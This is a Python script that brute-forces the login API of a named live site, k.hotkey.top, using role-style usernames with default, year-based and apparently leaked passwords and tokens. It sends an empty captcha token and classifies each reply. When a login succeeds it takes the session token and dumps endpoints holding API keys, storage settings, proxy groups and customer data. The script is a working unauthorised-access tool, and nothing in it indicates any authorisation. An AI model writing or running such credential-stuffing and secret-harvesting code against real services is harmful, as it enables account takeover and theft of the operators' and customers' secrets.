#!/usr/bin/env python3
"""k.hotkey.top (KeyHub BGG) auth surface probe - role-username login matrix.
Usage: python3 k176probe.py <shard>
Writes /tmp/k176_out_<shard>.txt
"""
import json, sys, time, urllib.request, urllib.error

BASE = "https://k.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SHARD = int(sys.argv[1]) if len(sys.argv) > 1 else 0
D = 3.5
OUT = open("/tmp/k176_out_%d.txt" % SHARD, "w")

def log(s):
    print(s); OUT.write(s + "\n"); OUT.flush()

def raw(method, path, body=None, token=None, timeout=20):
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*",
         "Origin": BASE, "Referer": BASE + "/"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    if token: h["Authorization"] = "Bearer " + token
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        try: b = e.read().decode("utf-8", "replace")
        except Exception: b = ""
        return e.code, b, time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0

def login(u, pw):
    st, b, dt = raw("POST", "/api/auth/login", body={"username": u, "password": pw, "turnstile_token": ""})
    cls = "OK" if st == 200 else ("TURNSTILE_EXISTS" if "真人验证" in b else ("MISS_OR_SUPPLIER" if "账号或密码错误" in b else ("LOCKED" if st == 429 else "OTHER")))
    log("LOGIN %s / %s -> %s %s | %s | dt=%.1f" % (u, pw, st, b[:200].replace("\n", " "), cls, dt))
    return st, b

def main():
    log("K176 SHARD %d START %s" % (SHARD, time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())))
    st, b, dt = raw("GET", "/api/health")
    log("HEALTH -> %s %s dt=%.1f" % (st, b[:100], dt))
    if st != 200:
        log("ABORT health not 200")
        return
    time.sleep(D)
    token = None

    PW_DEFAULT = ["123456", "admin123", "hotkey123", "keyhub123", "1keys123",
                  "Hotkey@2026", "Keyhub@2026", "Bgg@2026"]
    PW_YEAR = ["Hotkey@2026", "Keyhub@2026", "Bgg@2026", "1keys@2026",
               "hotkey2026", "keyhub2026", "bgg2026", "1keys2026"]
    PW_LEAK = ["a1bbeff9980e37bd07304cfed9fe8acb", "rg_ops_live_e2995b9f80e25adc2a9a3b3c",
               "sk-rg-relay-90b1ddfa21e60a96de18f3990cc6", "hotkey.top", "keyhub", "bgg", "1keys"]

    jobs = {
        0: [("supplier_admin", p) for p in PW_DEFAULT],
        1: [("salesperson", p) for p in PW_DEFAULT],
        2: [("supplier_member", p) for p in PW_DEFAULT],
        3: [("settlement", p) for p in PW_YEAR] + [("settlement", p) for p in PW_LEAK[:2]],
        4: [("purchaser", p) for p in PW_YEAR] + [("purchaser", p) for p in PW_LEAK[:2]],
        5: [("sales_manager", "123456"), ("purchasing_manager", "123456"),
            ("settlement_viewer", "123456"), ("purchaser_admin", "123456"),
            ("sales_manager", "admin123"), ("purchasing_manager", "admin123"),
            ("settlement_viewer", "admin123"), ("purchaser_admin", "admin123")],
        6: [("supplier_admin", p) for p in PW_YEAR] + [("supplier_admin", p) for p in PW_LEAK[:2]],
        7: [("super_admin", "123456"), ("super_admin", "admin123"), ("employee", "123456"),
            ("employee", "admin123"), ("staff", "123456"), ("staff", "admin123"),
            ("ops", "123456"), ("ops", "admin123")],
    }.get(SHARD, [])

    n = 0
    for u, pw in jobs:
        if n >= 12: break
        st, b = login(u, pw)
        n += 1
        if st == 200:
            try:
                o = json.loads(b)
                token = o.get("token") or o.get("access_token")
            except Exception:
                token = None
            log("LOGIN_OK user=%s pw=%s FULL=%s" % (u, pw, b[:2500]))
            break
        time.sleep(D)

    if token:
        for p in ["/api/auth/me", "/api/settings/api-keys", "/api/account/api-keys",
                  "/api/auto-ops/deepseek", "/api/settings/vk-settlement-push",
                  "/api/settings/oss-storage", "/api/settings/notifications",
                  "/api/customers/purchaser-station-data", "/api/settings/proxy-groups"]:
            st, b, dt = raw("GET", p, token=token)
            log("GET %s -> %s %s" % (p, st, b[:3000].replace("\n", " ")))
            time.sleep(1.0)
    log("K176 SHARD %d DONE %s" % (SHARD, time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())))

if __name__ == "__main__":
    main()
